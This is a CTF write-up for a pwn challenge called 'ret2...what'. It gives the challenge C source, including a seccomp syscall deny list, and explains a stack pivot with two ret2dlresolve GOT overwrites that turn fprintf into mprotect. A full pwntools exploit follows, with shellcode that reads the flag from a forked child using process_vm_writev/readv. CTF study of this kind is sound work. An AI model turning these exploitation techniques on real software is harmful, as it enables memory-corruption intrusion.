---
title: ret2...what
date: 2027-1-1
tags: 
- pwn
- author-fs
categories: BlahajCTF 2025
---
by {% person fs %}

Again, this was a writeup I was meant to make in 2025 and I completely forgot to so here it is. This is a userland challenge which revolves around ret2dlresolve but not that straightforward. Anyway, let's look at the challenge src code.

chall.c:

```c

// gcc -o chall chall.c -fno-stack-protector -no-pie -z relro -Wno-implicit-function-declaration -lseccomp
#include <stdio.h>
#include <stdlib.h>
#include <errno.h>
#include <string.h>
#include <seccomp.h>
#include <unistd.h>

void cleanUp()
{
    char buf[0x150] = {0};
    // oneLastShot
    fgets(buf, 0x160, stdin);
    return;
}

void taunt()
{
    pid_t pid = fork();
    if (pid == 0)
    {
        execl("./test", "test", (char *)NULL);
        perror("execl failed");
    }
}

void seccomp_()
{
    int rc;
    scmp_filter_ctx ctx;
    char *boohoo = ":(";
    char *stra = "Load Failed %s\n";
    ctx = seccomp_init(SCMP_ACT_ALLOW);
    if (ctx == NULL)
    {
        perror("seccomp_init");
        exit(1);
    }

    int blocked_syscalls[] = {
        SCMP_SYS(pread64),
        SCMP_SYS(readv),
        SCMP_SYS(execve),
        SCMP_SYS(readlink),
        SCMP_SYS(readahead),
        SCMP_SYS(readlinkat),
        SCMP_SYS(preadv),
        SCMP_SYS(openat),
        SCMP_SYS(openat2),
        SCMP_SYS(open),
        SCMP_SYS(creat),
        SCMP_SYS(sendfile),
        SCMP_SYS(fork),
        SCMP_SYS(execveat),
        SCMP_SYS(sendfile),
        SCMP_SYS(preadv2),
    };

    for (size_t i = 0; i < sizeof(blocked_syscalls) / sizeof(blocked_syscalls[0]); i++)
    {
        rc = seccomp_rule_add(ctx, SCMP_ACT_KILL_PROCESS, blocked_syscalls[i], 0);
        if (rc < 0)
        {
            fprintf(stderr, "Failed to block syscall %d\n", blocked_syscalls[i]);
            seccomp_release(ctx);
            exit(1);
        }
    }
    rc = seccomp_load(ctx);
    if (rc < 0)
    {
        perror("seccomp_load");
        fprintf(stderr, stra, boohoo);
        seccomp_release(ctx);
        cleanUp();
    }

    seccomp_release(ctx);
}

int main()
{
    char buf[0x100];
    char s[] = "Have you heard of 'Don't Tap the Glass'?\n";
    int n = 10;
    taunt();
    seccomp_();
    memset(s, (short)n, n);
    fgets(buf, 0x150, stdin);
    return 0;
}
```
test.c:

```c
#include <sys/mman.h>
#include <stdio.h>
#include <unistd.h>
#include <stdbool.h>
#include <fcntl.h>
#include <sched.h>

#include <string.h>

int main()
{
    alarm(0x1a);
    size_t size = 4096;

    void *ptr = mmap(NULL, size,
                     PROT_READ | PROT_WRITE,
                     MAP_PRIVATE | MAP_ANONYMOUS,
                     -1, 0);

    if (ptr == MAP_FAILED)
    {
        perror("mmap");
        return 1;
    }

    printf("Memory mapped at %p\n", ptr);
    pid_t pid = getpid();
    printf("PID: %d\n", pid);
    *(char *)ptr = 0x41;
    while (*(char *)ptr == 0x41)
    {
        usleep(100000);
    }
    char buf[0x100];
    int fd = open("./flag", O_RDONLY);
    read(fd, buf, 0x100);
    memcpy(ptr, buf, 0x30);
    sleep(10);
}
```

We see in the taunt() function, it creates a process by running ./test which as we can see from test.c,  mmaps a region that explicitly writes 0x41 into the region and enters an infinite waiting loop since it checks if the first byte of the region is 0x41 which it is. If the loop is broken, it will open the flag file and read it into the memory region. It then initializes seccomp which blocks a whole lot of syscalls (basically anything useful to getting the flag or shell) and finally presents a pretty obvious buffer overflow that is not so easily exploitable as no pop rdi gadgets or that kind of stuff is included. 

However, that does not mean the challenge is impossible as there exists a technique in glibc exploitation called ret2dlresolve which lets you resolve arbitrary symbols like system, puts, gets so on and so forth and you can even use this technique to overwrite GOT entires given partial RELRO is enabled. (I wont go into huge detail as to how this works because it is incredibly dense but I recommend reading https://syst3mfailure.io/ret2dl_resolve/ it's a great article)

Now, if you look hard enough at the asm of seccomp_, the arguments to the fprintf before cleanUp() is loaded as such mov rdi, [rbp-0x(something)] etc etc.

This means if you control rbp, you control the arguments of the registers.

So, you do a stackpivot to first overwrite stderr to the address of the start of bss, then do two ret2dlresolve to overwrite fprintf with mprotect and overwrite seccomp_release with a random function like puts. You then jump to the now overwritten fprintf in seccomp_ and set up your rbp such that the arguments are loaded as such mprotect(start of bss, 0x1000, 0x7).

now that your bss is executable and you are in cleanUp that gives you another overflow and you know your stack address (you stackpivoted to bss), you write ahellcode and overwrite rip to point to the address of the start of your shellcode.

What to write as shellcode? Seccomp blocks a lot of stuff so system() fails and there iss no way to get a fd to flag. But the child process that was forked from parent process can open and read the flag however it doesnt do so until the content within  the mmaped address in the child process has been modified

For this, you can use the process_vm_writev syscall to overwrite the content within the address of the child process from the parent process, do a nanosleep syscall to try to give enough time for the child process to open and read the flag, and process_vm_readv syscall to read the flag from the child process.

Exploit code

```py
from pwn import *

p=process("./chall_patched")
#p=remote("127.0.0.1",8000)
#p=remote("pwn-ret2what.finals.blahaj.sg","17399")
elf=ELF("./chall_patched")
context(os='linux',arch='amd64')
#gdb.attach(p)
#sleep(5)
rop=ROP(elf)

LEAVE_RET=0x0000000000401204
POP_RBP=0x00000000004011ad
GADGET=0x000000000040149c
RET=0x0000000000401016


p.recvuntil(b"Memory mapped at ")
mmaped_addr=int(p.recvuntil(b"\n")[:-1],16)
print(hex(mmaped_addr))

p.recvuntil(b"PID: ")
pid=p.recvuntil(b"\n")[:-1]
pid=int(pid.decode('utf-8'))

payload=b"A"*0x110+p64(0x404b00+0x110)+p64(GADGET)

p.sendline(payload)

payload=b"A"*0x110+p64(0x4040a0+0x110)+p64(GADGET)
p.sendline(payload)
##just need to overwrite stderr with start of bss
payload=p64(0x404000)+p64(0x0)+p64(0x0)+b"A"*(0x110-0x18)+p64(0x404b00+0x110)+p64(GADGET)
p.sendline(payload)
dlresolve3=Ret2dlresolvePayload(elf,symbol='mprotect',args=[],data_addr=0x404e00+0x30)
elf64_rel=dlresolve3.payload[-24:]
elf64_rel=p64(elf.got.fprintf)+elf64_rel[8:]
dlresolve3.payload=dlresolve3.payload[:-24]+elf64_rel

dlresolve4=Ret2dlresolvePayload(elf,symbol='puts',args=[],data_addr=0x404b00+0x30)
elf64_rel=dlresolve4.payload[-24:]
elf64_rel=p64(elf.got.seccomp_release)+elf64_rel[8:]
dlresolve4.payload=dlresolve4.payload[:-24]+elf64_rel

###overwrite seccomp_release with puts
rop=ROP(elf)
rop.ret2dlresolve(dlresolve4)
payload=b"A"*0x8
payload+=rop.chain()
payload+=p64(POP_RBP)
payload+=p64(0x404e00+0x110)
payload+=p64(GADGET)
print(hex(len(payload)))
payload+=dlresolve4.payload
payload+=b"A"*(0x118-len(payload))
payload+=p64(POP_RBP)
payload+=p64(0x404b00)
payload+=p64(LEAVE_RET)
input("")
p.sendline(payload)
###Overwrite fprintf with mprotect
rop=ROP(elf)
rop.ret2dlresolve(dlresolve3)
payload=b"C"*0x8
payload+=rop.chain()
payload+=p64(POP_RBP)
payload+=p64(0x404b00+0x110)
payload+=p64(GADGET)
print(hex(len(payload)))
payload+=dlresolve3.payload
payload+=b"A"*(0x118-len(payload))
payload+=p64(POP_RBP)
payload+=p64(0x404e00)
payload+=p64(LEAVE_RET)
input("")
p.sendline(payload)

shellcode=f"""
    mov rax, 0x137
    mov rdi, {pid}
    mov rsi, 0x404b80
    mov rdx, 1
    mov r10, 0x404b90
    mov r8, 1
    mov r9, 0
    syscall
    mov rax, 0x23
    mov rdi, 0x404ba0
    mov rsi, 0x404bb0
    syscall
    mov rax, 0x136
    mov rdi, {pid}
    mov rsi, 0x404b60
    mov rdx, 1
    mov r10, 0x404b70
    mov r8, 1
    mov r9, 0
    syscall
    xor rax, rax
    inc rax
    mov rdi, 0x1
    mov rsi, 0x404300
    mov rdx, 0x1000
    syscall
"""
###call mprotect
shellcode=asm(shellcode)
print(hex(len(shellcode)))
payload=p64(0x404f00)
payload+=p64(0x1000)+p64(0x7)
payload+=b"A"*(0xc0-len(payload))
#payload+=p64(0x404300)+p64(0x1)
payload+=b"A"*(0x110-len(payload))
payload+=p64(0x404b00+0x20)
payload+=p64(0x00000000004013af)
input("")
p.sendline(payload)

###forge iovec structures and execute shellcode
payload=shellcode+b"B"*6+p64(0x404300)+p64(0x100)+p64(mmaped_addr)+p64(0x100)
print(hex(len(payload)))
payload+=p64(0x404b5a)+p64(0x1)+p64(mmaped_addr)+p64(0x1)
payload+=p64(0x1)+p64(0x0)
payload+=p64(0x0)+p64(0x0)
payload+=b'A'*(0x150-len(payload))
payload+=p64(0x0)+p64(0x0000000000404c10-0x150)
print(hex(len(payload)))
p.sendline(payload)

p.interactive()
```
Actually, the first version of this challenge that I made revolved around chaining 4 ret2dlresolves but I thought that was hellish so I decided to reduce the number of times you needed to do it and instead focused on incorporating process_vm_read/write calls which are pretty niche ig in linux as a bonus technique
